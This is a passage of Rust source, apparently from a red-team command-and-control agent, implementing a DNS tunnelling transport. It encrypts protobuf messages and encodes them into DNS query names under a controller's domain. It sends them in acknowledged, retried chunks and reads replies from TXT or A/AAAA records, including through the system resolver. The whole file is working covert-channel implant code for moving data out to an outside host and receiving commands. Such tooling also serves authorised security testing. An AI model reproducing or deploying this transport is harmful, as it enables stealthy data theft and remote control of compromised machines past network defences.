use crate::Transport;
use anyhow::{Context, Result};
use hickory_resolver::system_conf::read_system_conf;
use pb::c2::*;
use pb::config::Config;
use pb::conv::*;
use prost::Message;
use std::sync::mpsc::{Receiver, Sender};
use tokio::net::UdpSocket;

// Protocol limits
const MAX_LABEL_LENGTH: usize = 63;
const MAX_DNS_NAME_LENGTH: usize = 253;
const DNS_RESPONSE_BUF_SIZE: usize = 4096;
const DNS_QUERY_TIMEOUT_SECS: u64 = 5; // DNS query timeout in seconds

use crate::conv;
const MAX_DATA_SIZE: usize = 50 * 1024 * 1024; // 50MB max data size

/// DNS record type for queries
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[allow(clippy::upper_case_acronyms)]
pub enum DnsRecordType {
    TXT,  // Text records (default, base32 encoded)
    A,    // IPv4 address records (binary data)
    AAAA, // IPv6 address records (binary data)
}

/// DNS transport using stateless packet protocol with protobuf
#[derive(Debug, Clone)]
#[allow(clippy::upper_case_acronyms)]
pub struct DNS {
    base_domain: String,
    dns_server: String,
    record_type: DnsRecordType, // DNS record type to use for queries
}

impl DNS {
    /// Marshal request using ChaCha encoding
    fn marshal_with_codec<Req, Resp>(msg: Req) -> Result<Vec<u8>>
    where
        Req: Message + Send + 'static,
        Resp: Message + Default + Send + 'static,
    {
        pb::xchacha::encode_with_chacha::<Req, Resp>(msg)
    }

    /// Unmarshal response using ChaCha encoding
    fn unmarshal_with_codec<Req, Resp>(data: &[u8]) -> Result<Resp>
    where
        Req: Message + Send + 'static,
        Resp: Message + Default + Send + 'static,
    {
        pb::xchacha::decode_with_chacha::<Req, Resp>(data)
    }

    /// Calculate maximum data size that will fit in DNS query
    fn calculate_max_chunk_size(&self, total_chunks: u32) -> usize {
        // DNS limit: total_length <= 253
        // Format: <label1>.<label2>....<labelN>.<base_domain>
        // total_length = encoded_length + ceil(encoded_length / 63) + base_domain_length

        let base_domain_len = self.base_domain.len();
        let available = MAX_DNS_NAME_LENGTH.saturating_sub(base_domain_len);

        // Calculate max encoded length where: encoded + ceil(encoded/63) <= available
        // For n complete labels (63 chars each): n*63 + n = n*64
        // So: floor(available / 64) * 63 gives us the safe amount
        let complete_labels = available / 64;
        let max_encoded_length = complete_labels * 63;

        // Base32: 5 bytes protobuf -> 8 chars encoded
        // protobuf_length = encoded_length * 5 / 8
        let max_protobuf_length = (max_encoded_length * 5) / 8;

        // Calculate protobuf overhead with worst-case varint sizes
        let sample_packet = ConvPacket {
            r#type: PacketType::Data as i32,
            sequence: total_chunks,
            conversation_id: "a".repeat(conv::CONV_ID_LENGTH),
            data: vec![],
            crc32: 0xFFFFFFFF,
            acks: vec![],
            nacks: vec![],
        };

        let overhead = sample_packet.encoded_len();

        // Max data size is what fits after overhead
        max_protobuf_length.saturating_sub(overhead)
    }

    /// Encode data using Base32 (DNS-safe, case-insensitive)
    fn encode_data(data: &[u8]) -> String {
        // Use RFC4648 alphabet (A-Z, 2-7) without padding, converted to lowercase
        base32::encode(base32::Alphabet::Rfc4648 { padding: false }, data).to_lowercase()
    }

    /// Build DNS query subdomain from packet
    /// Format: <base32_encoded_packet>.<base_domain>
    /// Base32 data is split into 63-char labels, total length <= 253 chars
    fn build_subdomain(&self, packet: &ConvPacket) -> Result<String> {
        // Serialize packet to protobuf
        let mut buf = Vec::new();
        packet.encode(&mut buf)?;

        // Encode entire packet as Base32 (includes all metadata)
        let encoded = Self::encode_data(&buf);

        // Calculate total length
        let base_domain_len = self.base_domain.len();
        let num_labels = encoded.len().div_ceil(MAX_LABEL_LENGTH);
        let total_len = encoded.len() + num_labels + base_domain_len; // +num_labels for dots between labels, +1 for dot before base_domain

        if total_len > MAX_DNS_NAME_LENGTH {
            return Err(anyhow::anyhow!(
                "DNS query too long: {} chars (max {}). protobuf={} bytes, encoded={} chars, labels={}, base_domain={} chars. Data in packet was {} bytes.",
                total_len,
                MAX_DNS_NAME_LENGTH,
                buf.len(),
                encoded.len(),
                num_labels,
                base_domain_len,
                packet.data.len()
            ));
        }

        // Split encoded data
        let mut labels = Vec::new();
        let mut remaining = encoded.as_str();
        while remaining.len() > MAX_LABEL_LENGTH {
            let (chunk, rest) = remaining.split_at(MAX_LABEL_LENGTH);
            labels.push(chunk);
            remaining = rest;
        }
        if !remaining.is_empty() {
            labels.push(remaining);
        }

        // Build final domain: <label1>.<label2>....<base_domain>
        labels.push(&self.base_domain);
        Ok(labels.join("."))
    }

    /// Send packet and get response
    async fn send_packet(&self, packet: ConvPacket) -> Result<Vec<u8>> {
        let subdomain = self.build_subdomain(&packet).map_err(|e| {
            #[cfg(feature = "print_debug")]
            log::error!(
                "DNS: Failed to build subdomain for packet type={}, seq={}: {}",
                packet.r#type,
                packet.sequence,
                e
            );
            e
        })?;
        let (query, txid) = self.build_dns_query(&subdomain)?;

        // Use the configured DNS server (agent handles retry logic at transport level)
        self.try_dns_query(&self.dns_server, &query, txid)
            .await
            .map_err(|e| {
                #[cfg(feature = "print_debug")]
                log::error!(
                    "DNS: Query failed for packet type={}, seq={}, conv_id={}: {}",
                    packet.r#type,
                    packet.sequence,
                    packet.conversation_id,
                    e
                );
                e
            })
    }

    /// Try a single DNS query against a specific server
    async fn try_dns_query(
        &self,
        server: &str,
        query: &[u8],
        expected_txid: u16,
    ) -> Result<Vec<u8>> {
        // Create UDP socket with timeout
        let socket = UdpSocket::bind("0.0.0.0:0")
            .await
            .context("failed to bind UDP socket")?;

        socket
            .connect(server)
            .await
            .with_context(|| format!("failed to connect to DNS server {}", server))?;

        // Send query
        socket
            .send(query)
            .await
            .context("failed to send DNS query")?;

        // Receive response with timeout
        let mut buf = vec![0u8; DNS_RESPONSE_BUF_SIZE];
        let timeout_duration = std::time::Duration::from_secs(DNS_QUERY_TIMEOUT_SECS);
        let len = tokio::time::timeout(timeout_duration, socket.recv(&mut buf))
            .await
            .map_err(|_| anyhow::anyhow!("DNS query timeout after {}s", DNS_QUERY_TIMEOUT_SECS))?
            .context("failed to receive DNS response")?;
        buf.truncate(len);

        // If the response is truncated (TC bit set), the full answer is
        // available over TCP. Retry over TCP so we don't lose part of a
        // multi-record TXT payload.
        if buf.len() >= 3 && buf[2] & 0x02 == 0x02 {
            return self.try_dns_query_tcp(server, query, expected_txid).await;
        }

        // Parse and validate response
        self.parse_dns_response(&buf, expected_txid)
    }

    /// Try a single DNS query over TCP (used when the UDP response is truncated).
    async fn try_dns_query_tcp(
        &self,
        server: &str,
        query: &[u8],
        expected_txid: u16,
    ) -> Result<Vec<u8>> {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        use tokio::net::TcpStream;

        // The server may be "host:port" or "host". Normalize to a TcpStream.
        let (host, port) = match server.rsplit_once(':') {
            Some((h, p)) => (h.to_string(), p.to_string()),
            None => (server.to_string(), "53".to_string()),
        };
        let addr = format!("{}:{}", host, port);
        let mut stream = tokio::time::timeout(
            std::time::Duration::from_secs(DNS_QUERY_TIMEOUT_SECS),
            TcpStream::connect(&addr),
        )
        .await
        .map_err(|_| anyhow::anyhow!("DNS TCP connect timeout after {}s", DNS_QUERY_TIMEOUT_SECS))?
        .with_context(|| format!("failed to connect to DNS server {} over TCP", addr))?;

        // DNS over TCP: 2-byte length prefix followed by the message.
        let mut framed = Vec::with_capacity(query.len() + 2);
        framed.extend_from_slice(&(query.len() as u16).to_be_bytes());
        framed.extend_from_slice(query);

        stream
            .write_all(&framed)
            .await
            .context("failed to send DNS query over TCP")?;

        // Read the 2-byte length prefix, then the full response.
        let mut len_buf = [0u8; 2];
        tokio::time::timeout(
            std::time::Duration::from_secs(DNS_QUERY_TIMEOUT_SECS),
            stream.read_exact(&mut len_buf),
        )
        .await
        .map_err(|_| anyhow::anyhow!("DNS TCP read timeout after {}s", DNS_QUERY_TIMEOUT_SECS))?
        .context("failed to read DNS response length over TCP")?;
        let resp_len = u16::from_be_bytes(len_buf) as usize;

        let mut resp = vec![0u8; resp_len];
        tokio::time::timeout(
            std::time::Duration::from_secs(DNS_QUERY_TIMEOUT_SECS),
            stream.read_exact(&mut resp),
        )
        .await
        .map_err(|_| anyhow::anyhow!("DNS TCP read timeout after {}s", DNS_QUERY_TIMEOUT_SECS))?
        .context("failed to read DNS response over TCP")?;

        // Parse and validate response
        self.parse_dns_response(&resp, expected_txid)
    }

    /// Build DNS query packet with random transaction ID
    fn build_dns_query(&self, domain: &str) -> Result<(Vec<u8>, u16)> {
        let mut query = Vec::new();

        // Transaction ID
        let txid = rand::random::<u16>();
        query.extend_from_slice(&txid.to_be_bytes());
        // Flags: standard query
        query.extend_from_slice(&[0x01, 0x00]);
        // Questions: 1
        query.extend_from_slice(&[0x00, 0x01]);
        // Answer RRs: 0
        query.extend_from_slice(&[0x00, 0x00]);
        // Authority RRs: 0
        query.extend_from_slice(&[0x00, 0x00]);
        // Additional RRs: 0
        query.extend_from_slice(&[0x00, 0x00]);

        // Question section
        for label in domain.split('.') {
            if label.is_empty() {
                continue;
            }
            query.push(label.len() as u8);
            query.extend_from_slice(label.as_bytes());
        }
        query.push(0x00); // End of domain

        // Type and Class based on record_type
        match self.record_type {
            DnsRecordType::TXT => {
                // Type: TXT (16)
                query.extend_from_slice(&[0x00, 0x10]);
            }
            DnsRecordType::A => {
                // Type: A (1)
                query.extend_from_slice(&[0x00, 0x01]);
            }
            DnsRecordType::AAAA => {
                // Type: AAAA (28)
                query.extend_from_slice(&[0x00, 0x1c]);
            }
        }
        // Class: IN (1)
        query.extend_from_slice(&[0x00, 0x01]);

        // EDNS0 OPT pseudo-record (RFC 6891). We advertise the classic
        // 512-byte payload size so middleboxes / recursive resolvers do not
        // mark our responses as malformed; tavern's redirector echoes this
        // OPT with the same 512-byte ceiling (see sendDNSResponse). Without
        // it, some recursors (e.g. Google Public DNS) can truncate larger
        // answers or serve empty/SERVFAIL to clients that don't signal EDNS0.
        query.extend_from_slice(&[
            0x00, // root name
            0x00, 0x29, // type OPT (41)
            0x02, 0x00, // class = UDP payload size (512)
            0x00, 0x00, 0x00, 0x00, // TTL: ext rcode/version/flags (0)
            0x00, 0x00, // RDLEN 0
        ]);

        Ok((query, txid))
    }

    /// Parse DNS response based on record type, validating transaction ID
    fn parse_dns_response(&self, response: &[u8], expected_txid: u16) -> Result<Vec<u8>> {
        if response.len() < 12 {
            return Err(anyhow::anyhow!("DNS response too short"));
        }

        // Validate transaction ID
        let response_txid = u16::from_be_bytes([response[0], response[1]]);
        if response_txid != expected_txid {
            return Err(anyhow::anyhow!(
                "DNS transaction ID mismatch: expected {}, got {}",
                expected_txid,
                response_txid
            ));
        }

        // Read answer count from header
        let answer_count = u16::from_be_bytes([response[6], response[7]]) as usize;

        // Skip to answer section
        let mut offset = 12;

        // Skip question section
        while offset < response.len() && response[offset] != 0 {
            let len = response[offset] as usize;
            offset += len + 1;
        }
        offset += 5; // Skip null terminator, type, and class

        // Parse all answer records and concatenate data
        let mut all_data = Vec::new();

        for _ in 0..answer_count {
            if offset + 2 > response.len() {
                return Err(anyhow::anyhow!("Invalid DNS response format"));
            }

            // Skip the answer owner name.
            // Recursive resolvers may return the name either as a 2-byte
            // compression pointer (as tavern emits, 0xC00C) or re-encoded as
            // a full expanded sequence of length-prefixed labels. Both forms
            // must be handled before reading TYPE (2), CLASS (2), TTL (4).
            if response[offset] & 0xC0 == 0xC0 {
                // Compression pointer: 2 bytes (offset into the message).
                offset += 2;
            } else {
                // Expanded name: length-prefixed labels terminated by a 0 byte.
                loop {
                    if offset >= response.len() {
                        return Err(anyhow::anyhow!("Invalid DNS response format"));
                    }
                    let label_len = response[offset] as usize;
                    offset += 1;
                    if label_len == 0 {
                        break; // Root label (end of name)
                    }
                    if offset + label_len > response.len() {
                        return Err(anyhow::anyhow!("Invalid DNS record length"));
                    }
                    offset += label_len;
                }
            }

            if offset + 8 > response.len() {
                return Err(anyhow::anyhow!("Invalid DNS response format"));
            }

            // Skip type (2), class (2), TTL (4)
            offset += 8;

            // Read data length
            let data_len = u16::from_be_bytes([response[offset], response[offset + 1]]) as usize;
            offset += 2;

            if offset + data_len > response.len() {
                return Err(anyhow::anyhow!("Invalid DNS record length"));
            }

            // Parse based on record type
            match self.record_type {
                DnsRecordType::TXT => {
                    // TXT records have length-prefixed strings
                    let mut txt_offset = offset;
                    while txt_offset < offset + data_len {
                        let str_len = response[txt_offset] as usize;
                        txt_offset += 1;
                        if txt_offset + str_len > offset + data_len {
                            break;
                        }
                        all_data.extend_from_slice(&response[txt_offset..txt_offset + str_len]);
                        txt_offset += str_len;
                    }
                }
                DnsRecordType::A | DnsRecordType::AAAA => {
                    // A records are 4 bytes, AAAA records are 16 bytes - append raw binary
                    all_data.extend_from_slice(&response[offset..offset + data_len]);
                }
            }

            offset += data_len;
        }

        // For A/AAAA records, data is base32-encoded text that needs decoding
        if matches!(self.record_type, DnsRecordType::A | DnsRecordType::AAAA) {
            // Trim null bytes from padding in A/AAAA records
            while all_data.last() == Some(&0) {
                all_data.pop();
            }

            let encoded_str =
                String::from_utf8(all_data).context("invalid UTF-8 in A/AAAA response")?;
            all_data = base32::decode(
                base32::Alphabet::Rfc4648 { padding: false },
                &encoded_str.to_uppercase(),
            )
            .ok_or_else(|| anyhow::anyhow!("base32 decode failed"))
            .context("failed to decode base32 from A/AAAA records")?;
        }

        Ok(all_data)
    }

    async fn dns_exchange<Req, Resp>(&mut self, request: Req, method_code: &str) -> Result<Resp>
    where
        Req: Message + Send + 'static,
        Resp: Message + Default + Send + 'static,
    {
        // Marshal request
        let request_data = Self::marshal_with_codec::<Req, Resp>(request)?;

        // Send raw bytes and unmarshal response
        let response_data = self.dns_exchange_raw(request_data, method_code).await?;
        Self::unmarshal_with_codec::<Req, Resp>(&response_data)
    }

    /// Validate request data and calculate optimal chunking strategy
    fn validate_and_prepare_chunks(&self, request_data: &[u8]) -> Result<(usize, usize, u32)> {
        // Validate data size
        if request_data.len() > MAX_DATA_SIZE {
            return Err(anyhow::anyhow!(
                "Request data exceeds maximum size: {} bytes > {} bytes",
                request_data.len(),
                MAX_DATA_SIZE
            ));
        }

        // Calculate exact chunk_size and total_chunks using varint boundary solving
        // Protobuf varints encode differently based on value:
        // [1, 127] → 1 byte, [128, 16383] → 2 bytes, [16384, 2097151] → 3 bytes
        let (chunk_size, total_chunks) = if request_data.is_empty() {
            (self.calculate_max_chunk_size(1), 1)
        } else {
            let varint_ranges = [(1u32, 127u32), (128u32, 16383u32), (16384u32, 2097151u32)];

            let mut result = None;
            for (min_chunks, max_chunks) in varint_ranges.iter() {
                // Calculate overhead assuming worst case (max sequence in this range)
                let chunk_size = self.calculate_max_chunk_size(*max_chunks);
                let total_chunks = request_data.len().div_ceil(chunk_size).max(1);

                // Check if the calculated total_chunks falls within this range
                if total_chunks >= *min_chunks as usize && total_chunks <= *max_chunks as usize {
                    // Found the correct range - this is exact
                    result = Some((chunk_size, total_chunks));
                    break;
                }
            }

            // Fallback for very large data
            result.unwrap_or_else(|| {
                let chunk_size = self.calculate_max_chunk_size(2097151);
                let total_chunks = request_data.len().div_ceil(chunk_size).max(1);
                (chunk_size, total_chunks)
            })
        };

        let data_crc = conv::calculate_crc32(request_data);

        #[cfg(feature = "print_debug")]
        log::debug!(
            "DNS: Request size={} bytes, chunks={}, chunk_size={} bytes, crc32={:#x}",
            request_data.len(),
            total_chunks,
            chunk_size,
            data_crc
        );

        Ok((chunk_size, total_chunks, data_crc))
    }

    /// Send INIT packet to start a new conversation
    async fn send_init_packet(
        &mut self,
        conv_id: &str,
        method_code: &str,
        total_chunks: usize,
        data_size: usize,
        data_crc: u32,
    ) -> Result<()> {
        let init_payload = InitPayload {
            method_code: method_code.to_string(),
            total_chunks: total_chunks as u32,
            data_crc32: data_crc,
            file_size: data_size as u32,
        };
        let mut init_payload_bytes = Vec::new();
        init_payload.encode(&mut init_payload_bytes)?;

        #[cfg(feature = "print_debug")]
        log::debug!(
            "DNS: INIT packet - conv_id={}, method={}, total_chunks={}, file_size={}, data_crc32={:#x}",
            conv_id, method_code, total_chunks, data_size, data_crc
        );

        let init_packet = ConvPacket {
            r#type: PacketType::Init as i32,
            sequence: 0,
            conversation_id: conv_id.to_string(),
            data: init_payload_bytes,
            crc32: 0,
            acks: vec![],
            nacks: vec![],
        };

        self.send_packet(init_packet).await.with_context(|| {
            format!(
                "failed to send INIT packet for conv_id={}, method={}",
                conv_id, method_code
            )
        })?;

        Ok(())
    }

    /// Process a single chunk response and extract ACKs/NACKs
    fn process_chunk_response(
        response_data: &[u8],
        seq_num: u32,
        total_chunks: usize,
    ) -> Result<(Vec<u32>, Vec<u32>)> {
        let max_seq = u32::try_from(total_chunks).unwrap_or(u32::MAX);
        match conv::parse_status_response(response_data, max_seq) {
            Ok((acks, nacks)) => Ok((acks, nacks)),
            Err(_) => {
                #[cfg(feature = "print_debug")]
                log::debug!(
                    "DNS: Unknown response format ({} bytes), retrying chunk",
                    response_data.len()
                );
                Ok((Vec::new(), vec![seq_num]))
            }
        }
    }

    /// Send data chunks concurrently with windowed transmission
    async fn send_data_chunks_concurrent(
        &mut self,
        chunks: &[Vec<u8>],
        conv_id: &str,
        total_chunks: usize,
    ) -> Result<(
        std::collections::HashSet<u32>,
        std::collections::HashSet<u32>,
    )> {
        use std::collections::HashSet;

        let mut acknowledged = HashSet::new();
        let mut nack_set = HashSet::new();
        let mut send_tasks = Vec::new();

        for seq in 1..=total_chunks {
            let seq_u32 = seq as u32;

            if acknowledged.contains(&seq_u32) {
                continue;
            }

            let chunk = chunks[seq - 1].clone();
            let conv_id_clone = conv_id.to_string();
            let transport_clone = self.clone();

            // Spawn concurrent task for this packet
            let task = tokio::spawn(async move {
                let data_packet = ConvPacket {
                    r#type: PacketType::Data as i32,
                    sequence: seq_u32,
                    conversation_id: conv_id_clone,
                    data: chunk.clone(),
                    crc32: conv::calculate_crc32(&chunk),
                    acks: vec![],
                    nacks: vec![],
                };

                let result = transport_clone.send_packet(data_packet).await;
                (seq_u32, result)
            });

            send_tasks.push(task);

            // Limit concurrent tasks to conv::SEND_WINDOW_SIZE
            if send_tasks.len() >= conv::SEND_WINDOW_SIZE {
                if let Some(task) = send_tasks.first_mut() {
                    if let Ok(task_result) = task.await {
                        self.handle_chunk_task_result(
                            task_result,
                            &mut acknowledged,
                            &mut nack_set,
                            total_chunks,
                        )?;
                    }
                    send_tasks.remove(0);
                }
            }
        }

        // Wait for all remaining tasks to complete
        for task in send_tasks {
            if let Ok(task_result) = task.await {
                self.handle_chunk_task_result(
                    task_result,
                    &mut acknowledged,
                    &mut nack_set,
                    total_chunks,
                )?;
            }
        }

        Ok((acknowledged, nack_set))
    }

    /// Handle the result of a chunk transmission task
    fn handle_chunk_task_result(
        &self,
        task_result: (u32, Result<Vec<u8>>),
        acknowledged: &mut std::collections::HashSet<u32>,
        nack_set: &mut std::collections::HashSet<u32>,
        total_chunks: usize,
    ) -> Result<()> {
        match task_result {
            (seq_num, Ok(response_data)) => {
                let (acks, nacks) =
                    Self::process_chunk_response(&response_data, seq_num, total_chunks)?;
                acknowledged.extend(acks);
                nack_set.extend(nacks);
            }
            (seq_num, Err(e)) => {
                let err_msg = e.to_string();
                #[cfg(feature = "print_debug")]
                log::error!("Failed to send chunk {}: {}", seq_num, err_msg);

                // If packet is too long, this is a fatal error
                if err_msg.contains("DNS query too long") {
                    return Err(anyhow::anyhow!(
                        "Chunk {} is too large to fit in DNS query: {}",
                        seq_num,
                        err_msg
                    ));
                }

                // Otherwise, mark for retry
                nack_set.insert(seq_num);
            }
        }
        Ok(())
    }

    /// Retry NACKed chunks with retry limit
    async fn retry_nacked_chunks(
        &mut self,
        chunks: &[Vec<u8>],
        conv_id: &str,
        total_chunks: usize,
        mut nack_set: std::collections::HashSet<u32>,
        acknowledged: &mut std::collections::HashSet<u32>,
    ) -> Result<()> {
        use std::collections::HashMap;

        let mut retry_counts: HashMap<u32, usize> = HashMap::new();

        while !nack_set.is_empty() {
            let nacks_to_retry: Vec<u32> = nack_set.drain().collect();

            for nack_seq in nacks_to_retry {
                // Check retry limit
                let retries = retry_counts.entry(nack_seq).or_insert(0);
                if *retries >= conv::MAX_RETRIES_PER_CHUNK {
                    return Err(anyhow::anyhow!(
                        "Max retries exceeded for chunk {}",
                        nack_seq
                    ));
                }
                *retries += 1;

                #[cfg(feature = "print_debug")]
                log::debug!(
                    "DNS: Retrying chunk {} (attempt {}/{}) for conv_id={}",
                    nack_seq,
                    *retries,
                    conv::MAX_RETRIES_PER_CHUNK,
                    conv_id
                );

                // Skip if already acknowledged
                if acknowledged.contains(&nack_seq) {
                    continue;
                }

                if let Some(chunk) = chunks.get((nack_seq - 1) as usize) {
                    let retransmit_packet = ConvPacket {
                        r#type: PacketType::Data as i32,
                        sequence: nack_seq,
                        conversation_id: conv_id.to_string(),
                        data: chunk.clone(),
                        crc32: conv::calculate_crc32(chunk),
                        acks: vec![],
                        nacks: vec![],
                    };

                    match self.send_packet(retransmit_packet).await {
                        Ok(response_data) => {
                            let (acks, nacks) = Self::process_chunk_response(
                                &response_data,
                                nack_seq,
                                total_chunks,
                            )?;

                            // Process ACKs
                            for ack_seq in acks {
                                acknowledged.insert(ack_seq);
                                retry_counts.remove(&ack_seq);
                            }

                            // Process NACKs
                            for new_nack in nacks {
                                if !acknowledged.contains(&new_nack) {
                                    nack_set.insert(new_nack);
                                }
                            }
                        }
                        Err(e) => {
                            #[cfg(feature = "print_debug")]
                            log::debug!(
                                "DNS: Retry failed for chunk {} in conv_id={}: {}",
                                nack_seq,
                                conv_id,
                                e
                            );
                            // Retry failed - add back to NACK set
                            nack_set.insert(nack_seq);
                        }
                    }
                }
            }
        }

        Ok(())
    }

    /// Send COMPLETE packet to server to confirm successful receipt and cleanup conversation
    async fn send_complete_packet(&mut self, conv_id: &str) -> Result<()> {
        #[cfg(feature = "print_debug")]
        log::debug!("DNS: Sending COMPLETE packet for conv_id={}", conv_id);

        let complete_packet = ConvPacket {
            r#type: PacketType::Complete as i32,
            sequence: 0,
            conversation_id: conv_id.to_string(),
            data: vec![],
            crc32: 0,
            acks: vec![],
            nacks: vec![],
        };

        self.send_packet(complete_packet)
            .await
            .with_context(|| format!("failed to send COMPLETE packet for conv_id={}", conv_id))?;

        Ok(())
    }

    /// Decide whether a FETCH that returned an empty response should be retried.
    ///
    /// The redirector serves an empty TXT payload while its upstream gRPC call
    /// is still in flight; retry until the attempt budget is exhausted. Each
    /// retry also increments the FETCH `sequence` so the QNAME differs per
    /// attempt, avoiding recursive-resolver caching of the empty answer.
    fn fetch_should_retry(attempt: usize) -> bool {
        attempt + 1 < conv::FETCH_MAX_ATTEMPTS
    }

    /// The `sequence` used for a FETCH attempt. Incrementing per attempt keeps
    /// each retry's encoded QNAME distinct so recursive resolvers don't serve a
    /// cached empty "in progress" answer instead of forwarding the retry.
    fn fetch_sequence(total_chunks: usize, attempt: usize) -> u32 {
        (total_chunks + 1 + attempt) as u32
    }

    /// Fetch response from server, handling potentially chunked responses
    async fn fetch_response(&mut self, conv_id: &str, total_chunks: usize) -> Result<Vec<u8>> {
        #[cfg(feature = "print_debug")]
        log::debug!(
            "DNS: All {} chunks acknowledged, sending FETCH",
            total_chunks
        );

        // The redirector can answer a FETCH with an empty TXT payload while its
        // upstream gRPC call is still in flight. Retry (like the ICMP transport)
        // instead of failing the whole exchange; the server stores the response
        // shortly after and subsequent FETCHes return it.
        //
        // Each retry uses a distinct `sequence` so the encoded QNAME differs per
        // attempt: recursive resolvers cache the empty "in progress" answer with
        // a non-zero TTL, so re-sending the identical QNAME would just get re-served
        // the cached empty reply and never reach the redirector again. The server's
        // HandleFetch ignores `sequence` entirely (only ConversationId/Data matter), so
        // this is wire-safe.
        for attempt in 0..conv::FETCH_MAX_ATTEMPTS {
            let fetch_packet = ConvPacket {
                r#type: PacketType::Fetch as i32,
                sequence: Self::fetch_sequence(total_chunks, attempt),
                conversation_id: conv_id.to_string(),
                data: vec![],
                crc32: 0,
                acks: vec![],
                nacks: vec![],
            };

            let end_response = self.send_packet(fetch_packet).await.with_context(|| {
                format!(
                    "failed to fetch response from server for conv_id={}",
                    conv_id
                )
            })?;

            #[cfg(feature = "print_debug")]
            log::debug!(
                "DNS: FETCH response received ({} bytes, attempt {}/{})",
                end_response.len(),
                attempt + 1,
                conv::FETCH_MAX_ATTEMPTS
            );

            // Upstream response not ready yet - retry after a short delay.
            if end_response.is_empty() {
                if Self::fetch_should_retry(attempt) {
                    tokio::time::sleep(std::time::Duration::from_millis(200)).await;
                    continue;
                }
                return Err(anyhow::anyhow!(
                    "Server returned empty response after {} FETCH attempts.",
                    conv::FETCH_MAX_ATTEMPTS
                ));
            }

            // Check if response is chunked
            if let Ok(metadata) = ResponseMetadata::decode(&end_response[..]) {
                if metadata.total_chunks > 0 {
                    return self
                        .fetch_chunked_response(conv_id, total_chunks, &metadata)
                        .await;
                }
            }

            // Response successfully received, send COMPLETE packet
            self.send_complete_packet(conv_id).await?;

            return Ok(end_response);
        }

        unreachable!("FETCH loop always returns or errors")
    }

    fn min_response_chunk_size(&self) -> usize {
        match self.record_type {
            DnsRecordType::TXT => 400,
            DnsRecordType::AAAA => 128,
            DnsRecordType::A => 64,
        }
    }

    async fn fetch_chunked_response(
        &mut self,
        conv_id: &str,
        base_sequence: usize,
        metadata: &ResponseMetadata,
    ) -> Result<Vec<u8>> {
        let total_chunks =
            conv::validate_response_metadata(metadata, self.min_response_chunk_size())?;
        let expected_crc = metadata.data_crc32;
        let mut full_response = Vec::new();

        #[cfg(feature = "print_debug")]
        log::debug!(
            "DNS: Fetching chunked response - {} chunks, expected_crc={:#x}, conv_id={}",
            total_chunks,
            expected_crc,
            conv_id
        );

        for chunk_idx in 1..=total_chunks {
            let fetch_payload = FetchPayload {
                chunk_index: chunk_idx as u32,
            };
            let mut fetch_payload_bytes = Vec::new();
            fetch_payload.encode(&mut fetch_payload_bytes)?;

            let fetch_packet = ConvPacket {
                r#type: PacketType::Fetch as i32,
                sequence: (base_sequence as u32 + 2 + chunk_idx as u32),
                conversation_id: conv_id.to_string(),
                data: fetch_payload_bytes,
                crc32: 0,
                acks: vec![],
                nacks: vec![],
            };

            let chunk_data = self.send_packet(fetch_packet).await.with_context(|| {
                format!(
                    "failed to fetch response chunk {}/{} for conv_id={}",
                    chunk_idx, total_chunks, conv_id
                )
            })?;
            if chunk_data.is_empty() {
                return Err(anyhow::anyhow!(
                    "empty response chunk {}/{} for conv_id={}",
                    chunk_idx,
                    total_chunks,
                    conv_id
                ));
            }
            if full_response.len().saturating_add(chunk_data.len()) > MAX_DATA_SIZE {
                return Err(anyhow::anyhow!(
                    "chunked response exceeds maximum size {} bytes for conv_id={}",
                    MAX_DATA_SIZE,
                    conv_id
                ));
            }
            full_response.extend_from_slice(&chunk_data);
        }

        let actual_crc = conv::calculate_crc32(&full_response);
        if actual_crc != expected_crc {
            return Err(anyhow::anyhow!(
                "Response CRC mismatch for conv_id={}: expected {:#x}, got {:#x}",
                conv_id,
                expected_crc,
                actual_crc
            ));
        }

        // Response successfully received and verified, send COMPLETE packet
        self.send_complete_packet(conv_id).await?;

        Ok(full_response)
    }

    async fn dns_exchange_raw(
        &mut self,
        request_data: Vec<u8>,
        method_code: &str,
    ) -> Result<Vec<u8>> {
        // Validate and prepare chunks
        let (chunk_size, total_chunks, data_crc) = self
            .validate_and_prepare_chunks(&request_data)
            .with_context(|| {
                format!("failed to validate request data for method={}", method_code)
            })?;

        // Generate conversation ID
        let conv_id = conv::generate_conv_id();

        // Send INIT packet
        self.send_init_packet(
            &conv_id,
            method_code,
            total_chunks,
            request_data.len(),
            data_crc,
        )
        .await?;

        // Prepare chunks
        let chunks: Vec<Vec<u8>> = request_data
            .chunks(chunk_size)
            .map(|chunk| chunk.to_vec())
            .collect();

        // Send all chunks using concurrent windowed transmission
        let (mut acknowledged, nack_set) = self
            .send_data_chunks_concurrent(&chunks, &conv_id, total_chunks)
            .await
            .with_context(|| {
                format!(
                    "failed to send data chunks for conv_id={}, method={}",
                    conv_id, method_code
                )
            })?;

        // Retry NACKed chunks
        self.retry_nacked_chunks(&chunks, &conv_id, total_chunks, nack_set, &mut acknowledged)
            .await
            .with_context(|| {
                format!(
                    "failed to retry NACKed chunks for conv_id={}, method={}",
                    conv_id, method_code
                )
            })?;

        // Verify all chunks acknowledged
        if acknowledged.len() != total_chunks {
            return Err(anyhow::anyhow!(
                "Not all chunks acknowledged after max retries for conv_id={}, method={}: {}/{} chunks. Missing: {:?}",
                conv_id,
                method_code,
                acknowledged.len(),
                total_chunks,
                (1..=total_chunks as u32)
                    .filter(|seq| !acknowledged.contains(seq))
                    .collect::<Vec<_>>()
            ));
        }

        // Fetch response from server
        self.fetch_response(&conv_id, total_chunks)
            .await
            .with_context(|| {
                format!(
                    "failed to fetch final response for conv_id={}, method={}",
                    conv_id, method_code
                )
            })
    }
}

#[async_trait::async_trait]
impl Transport for DNS {
    fn clone_box(&self) -> Box<dyn Transport + Send + Sync> {
        Box::new(self.clone())
    }

    fn init() -> Self {
        DNS {
            base_domain: String::new(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        }
    }

    fn new(config: Config) -> Result<Self> {
        // Extract URI (dns_server address) and extra config from config
        let uri = crate::transport::extract_uri_from_config(&config)?;

        let dns_server = if uri == "dns://*" {
            // Use system DNS resolver
            let (sys_config, _opts) =
                read_system_conf().context("failed to read system DNS configuration")?;

            // Filter to only IPv4 addresses
            let server = sys_config
                .name_servers()
                .iter()
                .find(|s| s.socket_addr.is_ipv4())
                .context("no IPv4 DNS server found in system configuration")?;
            format!("{}:53", server.socket_addr.ip())
        } else {
            // Parse dns://host or dns://host:port
            let host_port = uri
                .strip_prefix("dns://")
                .context("invalid DNS URI scheme")?;

            if host_port.contains(':') {
                // Port already provided
